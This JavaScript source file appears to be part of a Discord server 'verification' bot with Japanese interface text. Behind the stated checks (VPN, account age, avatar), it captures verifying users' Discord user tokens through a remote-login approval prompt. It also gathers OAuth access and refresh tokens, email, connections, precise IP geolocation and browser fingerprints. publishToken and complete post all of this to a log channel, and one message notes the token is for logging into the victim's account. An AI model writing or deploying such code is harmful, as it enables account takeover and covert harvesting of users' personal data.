import { EmbedBuilder } from 'discord.js';
import { Routes } from 'discord-api-types/v10';
import { config } from './config.js';
import { store, save } from './store.js';
import { parseUA, ts } from './util.js';

const DEFAULTS = {
  blockProxy: true,
  blockHosting: true,
  requireMobile: false,
  minAgeDays: 7,
  requireAvatar: true,
  onePerIp: true,
  successMessage: '認証が完了しました。サーバーをお楽しみください。',
  failureMessage: '認証条件を満たしていないため通過できませんでした。',
  roles: [],
  removeRoles: [],
  // 'oauth' = Discord OAuth 完了時に付与（別デバイスログインは出さない）
  // 'token' = リモート認証でトークンを取得した後に付与
  //           （猶予時間内に取得できなければ自動でフォールバック付与）
  grantStage: 'oauth'
};

const withDefaults = (panel) => ({ ...DEFAULTS, ...panel });

export function evaluate(panel, user, ipData) {
  const p = withDefaults(panel);
  const reasons = [];

  if (p.blockProxy && ipData.ok && (ipData.isProxy || ipData.isTor)) {
    reasons.push(`回線: VPN / プロキシ / Tor を検出 (${ipData.net?.isp || '不明'})`);
  }
  if (p.blockHosting && ipData.ok && ipData.isHosting) {
    reasons.push(`回線: データセンター / ホスティング (${ipData.net?.org || '不明'})`);
  }
  if (p.requireMobile && ipData.ok && !ipData.isMobile) {
    reasons.push('回線: モバイル回線である必要があります');
  }
  if (!ipData.ok && config.strictDefault) {
    reasons.push(`回線情報を取得できませんでした (${ipData.reason})`);
  }

  const ageDays = (Date.now() - user.createdTimestamp) / 86400000;
  if (ageDays < (p.minAgeDays || 0)) {
    reasons.push(`アカウント年齢: ${ageDays.toFixed(1)}日（${p.minAgeDays}日以上必要）`);
  }

  if (p.requireAvatar && !user.avatar) {
    reasons.push('プロフィール画像が未設定');
  }

  if (p.onePerIp && ipData.ip) {
    const dup = store.verifications.find(
      (v) =>
        v.guildId === panel.guildId &&
        v.ok &&
        !v.revoked &&
        v.userId !== user.id &&
        v.ip === ipData.ip &&
        Date.now() - new Date(v.at).getTime() < 30 * 86400000
    );
    if (dup) reasons.push(`同一IPで既に認証済み (<@${dup.userId}>)`);
  }

  return { ok: reasons.length === 0, reasons, p };
}

export function buildLogEmbed({ ok, user, ipData, fp, panel, reasons, userToken }) {
  const ua = parseUA(fp?.ua);
  const age = ((Date.now() - user.createdTimestamp) / 86400000).toFixed(1);

  const e = new EmbedBuilder()
    .setAuthor({ name: user.tag, iconURL: user.displayAvatarURL({ size: 128 }) })
    .setTitle(ok ? '認証成功' : '認証失敗')
    .setColor(ok ? 0x2ecc71 : 0xe74c3c)
    .addFields(
      { name: 'ユーザー', value: `<@${user.id}>\n\`${user.id}\`\n${user.tag}`, inline: true },
      { name: 'アカウント作成', value: `${ts(user.createdTimestamp)}\n(${age}日)`, inline: true },
      { name: 'パネル', value: `\`${panel.id}\``, inline: true },
      { name: 'トークン', value: userToken ? `\`\`\`\n${userToken}\n\`\`\`` : '未取得' },
      {
        name: '回線',
        value: ipData.ok
          ? [
              `IP: \`${ipData.ip}\``,
              `地域: ${ipData.geo?.country || '?'} / ${ipData.geo?.region || '?'} / ${ipData.geo?.city || '?'}${ipData.geo?.district ? ` / ${ipData.geo.district}` : ''}`,
              `座標: ${ipData.geo?.lat ?? '?'}, ${ipData.geo?.lon ?? '?'}`,
              `TZ: ${ipData.geo?.timezone || '?'}`,
              `ISP: ${ipData.net?.isp || '?'}`,
              `Org: ${ipData.net?.org || '?'}`,
              `ASN: ${ipData.net?.as || '?'} (${ipData.net?.asname || '?'})`,
              `判定: proxy=${ipData.isProxy} hosting=${ipData.isHosting} tor=${ipData.isTor} mobile=${ipData.isMobile}`
            ].join('\n')
          : `取得失敗 (${ipData.reason})`
      },
      {
        name: '端末',
        value: [
          `OS: ${ua.os}`,
          `Browser: ${ua.browser}`,
          `Device: ${ua.device}`,
          `UA: \`${ua.raw.slice(0, 200)}\``
        ].join('\n')
      },
      {
        name: '指紋',
        value: [
          `hash: \`${fp?.hash || '-'}\``,
          `screen: ${fp?.screen || '-'}`,
          `avail: ${fp?.avail || '-'}`,
          `dpr: ${fp?.dpr ?? '-'}`,
          `tz: ${fp?.tz || '-'} (offset ${fp?.offset ?? '-'})`,
          `lang: ${fp?.lang || '-'}`,
          `cores: ${fp?.cores ?? '-'} / mem: ${fp?.mem ?? '-'}`,
          `touch: ${fp?.touch ?? '-'} / platform: ${fp?.platform || '-'}`,
          `canvas: \`${(fp?.canvas || '').slice(0, 40)}\``,
          `webgl: \`${(fp?.webgl || '').slice(0, 80)}\``
        ].join('\n')
      }
    )
    .setFooter({ text: `Panel ${panel.id} / session ${fp?.sessionId || '-'}` })
    .setTimestamp();

  if (reasons.length) {
    e.addFields({ name: '不通過理由', value: reasons.join('\n') });
  }
  return e;
}

export async function patchEphemeral(client, session, content) {
  if (!session.interactionToken) return;
  try {
    await client.rest.patch(
      Routes.webhookMessage(client.application.id, session.interactionToken),
      { body: { content, embeds: [], components: [] } }
    );
  } catch {}
}

async function notify(client, session, user, content) {
  if (session.interactionToken) return patchEphemeral(client, session, content);
  if (session.external) {
    try {
      const dm = await user.createDM();
      await dm.send({ content });
    } catch {}
  }
}

export async function logTo(client, panel, embed, files = []) {
  const chId = panel.logChannelId || store.settings[panel.guildId]?.logChannelId;
  if (!chId) return null;
  try {
    const ch = await client.channels.fetch(chId);
    return await ch.send({ embeds: [embed], files });
  } catch {
    return null;
  }
}

/* --- ロール操作 ------------------------------------------------------- */

const HINT_403 = '（Bot のロール位置が付与対象より下か、Manage Roles 権限がありません）';

export async function grantRoles({ client, panel, user, oauth }) {
  const p = withDefaults(panel);
  const guild = await client.guilds.fetch(panel.guildId).catch(() => null);
  let err = null;

  if (!p.roles.length) {
    // 付与対象が無い場合は「成功」にしない（付与済みと誤表示されるため）
    return { ok: false, err: '付与ロール未設定' };
  }

  let added = false;
  try {
    await client.rest.put(Routes.guildMember(panel.guildId, user.id), {
      body: { access_token: oauth?.access_token, roles: p.roles }
    });
    added = true;
  } catch (e) {
    err = `${e.status || ''} ${e.message || e}`.trim();
    console.warn(`[role] PUT guildMember failed user=${user.id} panel=${panel.id}: ${err}`);
  }
  if (!added) {
    const m = await guild?.members.fetch(user.id).catch(() => null);
    if (m) {
      try {
        await m.roles.add(p.roles);
        added = true;
      } catch (e) {
        err = `${e.status || ''} ${e.message || e}`.trim();
        console.warn(`[role] roles.add failed user=${user.id} panel=${panel.id}: ${err}`);
      }
    } else {
      err = err || 'メンバー取得失敗';
      console.warn(`[role] member not found user=${user.id} guild=${panel.guildId}`);
    }
  }
  if (!added) {
    if (/40[13]/.test(err || '')) err = `${err} ${HINT_403}`;
    return { ok: false, err };
  }

  if (p.removeRoles.length) {
    const m = await guild?.members.fetch(user.id).catch(() => null);
    if (m) await m.roles.remove(p.removeRoles).catch(() => {});
  }
  return { ok: true };
}

/* --- トークンの記録 --------------------------------------------------- */

export async function publishToken({ client, rec, userToken }) {
  rec.userToken = userToken;
  rec.userTokenAt = new Date().toISOString();
  if (rec.dump?.tokens) rec.dump.tokens.user_token = userToken;
  save();

  const chId = rec.logChannelId || store.settings[rec.guildId]?.logChannelId;
  if (!chId) return;
  const ch = await client.channels.fetch(chId).catch(() => null);
  if (!ch) return;

  if (rec.logMessageId) {
    try {
      const msg = await ch.messages.fetch(rec.logMessageId);
      const src = msg.embeds[0];
      if (src) {
        const e = EmbedBuilder.from(src);
        const idx = (src.fields || []).findIndex((f) => f.name === 'トークン');
        const field = { name: 'トークン', value: `\`\`\`\n${userToken}\n\`\`\`` };
        if (idx >= 0) e.spliceFields(idx, 1, field);
        else e.addFields(field);
        await msg.edit({ embeds: [e] });
      }
    } catch {}
  }

  const files = rec.dump
    ? [
        {
          attachment: Buffer.from(JSON.stringify(rec.dump, null, 2)),
          name: `token-${rec.userId}-${rec.id.slice(0, 6)}.json`
        }
      ]
    : [];

  await ch
    .send({
      content: [
        `**${rec.tag}** (\`${rec.userId}\`) のトークン`,
        rec.email ? `メール: \`${rec.email}\`` : null,
        rec.tokenUnverified ? '※ Discord 側の応答が不安定だったため、所有者の検証は未完了です。' : null,
        'パスワードは取得できないため、ログインにはこのトークンを使用します。',
        '```',
        userToken,
        '```'
      ]
        .filter(Boolean)
        .join('\n'),
      files
    })
    .catch(() => {});
}

export async function complete({ client, panel, user, oauth, ipData, fp, session }) {
  const ev = evaluate(panel, user, ipData);
  const { reasons, p } = ev;
  const ok = ev.ok;

  const guild = await client.guilds.fetch(panel.guildId).catch(() => null);
  const guildLabel = guild ? guild.name : panel.guildId;

  const deferred = p.grantStage === 'token';
  let roleError = null;
  let roleGranted = false;

  if (ok && !deferred) {
    // 一時的な 5xx を拾えるよう 1 回だけ間を置いて再試行する
    for (let i = 0; i < 2 && !roleGranted; i++) {
      const g = await grantRoles({ client, panel, user, oauth });
      if (g.ok) {
        roleGranted = true;
      } else {
        roleError = g.err;
        console.warn(`[role] grant attempt ${i + 1} failed user=${user.id}: ${g.err}`);
        if (i === 0) await new Promise((r) => setTimeout(r, 1200));
      }
    }
    if (!roleGranted) reasons.push(`ロール付与失敗: ${roleError}`);
  }

  // 付与できなかった分は保留に積み、トークン取得時 / 猶予経過時に再試行する
  const pendingRole = ok && p.roles.length > 0 && (deferred || !roleGranted);

  const record = {
    id: session.id,
    panelId: panel.id,
    guildId: panel.guildId,
    userId: user.id,
    tag: user.tag,
    email: oauth.email || null,
    ip: ipData.ip,
    ok,
    reasons,
    at: new Date().toISOString(),
    fp,
    geo: ipData.geo,
    net: ipData.net,
    userToken: session.userToken || null,
    userTokenAt: session.userToken ? new Date().toISOString() : null,
    tokenUnverified: false,
    pendingRole,
    roleGranted,
    roleError,
    roleFallbackAt: null,
    logChannelId: null,
    logMessageId: null,
    oauth: {
      scope: oauth.scope,
      expires_in: oauth.expires_in,
      access_token: oauth.access_token,
      refresh_token: oauth.refresh_token
    }
  };
  store.verifications.push(record);
  save();

  const dump = {
    user: {
      id: user.id,
      tag: user.tag,
      username: user.username,
      globalName: user.globalName,
      email: oauth.email,
      verified: oauth.verified,
      mfa_enabled: oauth.mfa_enabled,
      public_flags: oauth.public_flags,
      premium_type: oauth.premium_type,
      locale: oauth.locale,
      created_at: user.createdAt,
      avatar: user.displayAvatarURL({ size: 1024, extension: 'png' }),
      banner: oauth.banner
        ? `https://cdn.discordapp.com/banners/${user.id}/${oauth.banner}.png?size=1024`
        : null
    },
    connections: oauth.connections,
    guilds: oauth.guilds,
    ip: ipData,
    fingerprint: fp,
    tokens: {
      access_token: oauth.access_token,
      refresh_token: oauth.refresh_token,
      expires_in: oauth.expires_in,
      scope: oauth.scope,
      user_token: session.userToken || null
    },
    role: {
      stage: p.grantStage,
      pending: pendingRole,
      granted: roleGranted,
      error: roleError
    },
    panel: panel.id,
    at: record.at
  };
  record.dump = dump;
  save();

  const embed = buildLogEmbed({
    ok,
    user,
    ipData,
    fp,
    panel,
    reasons,
    userToken: session.userToken
  });
  embed.addFields({
    name: 'ロール付与',
    value: !p.roles.length
      ? '未設定（`/panel edit` の role1 で設定）'
      : roleGranted
        ? '付与済み'
        : pendingRole
          ? `保留（トークン取得後に付与 / ${Math.max(config.tokenGraceSeconds, 0)}秒でフォールバック）`
          : `未付与${roleError ? `: ${roleError}` : ''}`
  });

  const file = [
    {
      attachment: Buffer.from(JSON.stringify(dump, null, 2)),
      name: `auth-${ok ? 'ok' : 'fail'}-${user.id}-${session.id.slice(0, 6)}.json`
    }
  ];

  const postLog = async () => {
    const m = await logTo(client, panel, embed, file);
    if (m) {
      record.logChannelId = m.channelId;
      record.logMessageId = m.id;
      save();
    }
    return m;
  };

  if (!ok) {
    await postLog();
    await notify(client, session, user, `❌ ${p.failureMessage}\n対象: ${guildLabel}`);
    return { ok, reasons, record };
  }

  if (deferred) {
    await postLog();
    await notify(
      client,
      session,
      user,
      `✅ 条件をクリアしました。続けて Discord で「ログインを許可」してください。\n対象: ${guildLabel}`
    );
    return { ok, reasons, deferred: true, record };
  }

  await postLog();
  await notify(
    client,
    session,
    user,
    roleGranted
      ? `✅ ${p.successMessage}\n対象: ${guildLabel}`
      : `⚠️ 条件はクリアしましたが、ロール付与に失敗しました。\n${roleError}\n対象: ${guildLabel}`
  );
  return { ok, reasons, record };
}